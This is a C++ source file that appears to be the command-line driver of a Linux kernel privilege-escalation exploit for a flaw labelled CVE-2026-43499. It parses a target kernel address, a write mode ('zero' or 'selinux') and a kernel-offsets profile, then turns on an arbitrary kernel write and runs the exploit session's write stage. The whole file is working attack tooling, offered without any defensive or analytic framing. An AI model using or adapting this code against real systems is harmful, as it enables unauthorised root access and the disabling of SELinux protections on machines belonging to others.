#include "common.h"

#include "profile/entry.h"
#include "session/backend/cve_2026_43499_backend.hpp"
#include "support/fatal_error.hpp"

#include <array>
#include <cstdlib>
#include <string_view>

using namespace lsprivilege;

int main(int argc, char **argv) {
    try {
        if (argc != 4) {
            pr_error("usage: %s <nominal_hex_addr> <zero|selinux> <profile_path>\n",
                     argv[0]);
            return 1;
        }

        errno = 0;
        char *end = nullptr;
        const unsigned long long parsed = strtoull(argv[1], &end, 16);
        if (errno != 0 || parsed == 0 || !end || *end != '\0') {
            pr_error("invalid nominal address: %s\n", argv[1]);
            return 1;
        }

        const std::string_view mode(argv[2]);
        bool leaf = true;
        if (mode == "zero") {
            leaf = true;
        } else if (mode == "selinux") {
            leaf = false;
        } else {
            pr_error("unknown write mode: %s (expected zero or selinux)\n", argv[2]);
            return 1;
        }

        const char *profile_path = argv[3];
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{};
        if (profile_entry::read_priv1_file(profile_path, &decoded, release_buf.data(),
                                           release_buf.size(), &ids) != 0) {
            pr_error("cannot load profile: %s\n", profile_path);
            return 1;
        }
        if (decoded.route_kind() != profile::RouteKind::MulticastWaiter) {
            pr_error("profile route is not multicast_waiter\n");
            return 1;
        }

        auto &runtime = config::runtime_config_snapshot();
        runtime.write.enabled = true;
        runtime.write.image_addr = static_cast<uint64_t>(parsed);
        runtime.write.leaf = leaf;

        auto &session = session::g_exploit_session;
        const session::StageResult result =
                session::backend::Cve2026_43499Policy::run_write(session, decoded);
        return result == session::StageResult::Failed ? 1 : 0;
    } catch (const FatalError &) {
        return 1;
    }
}
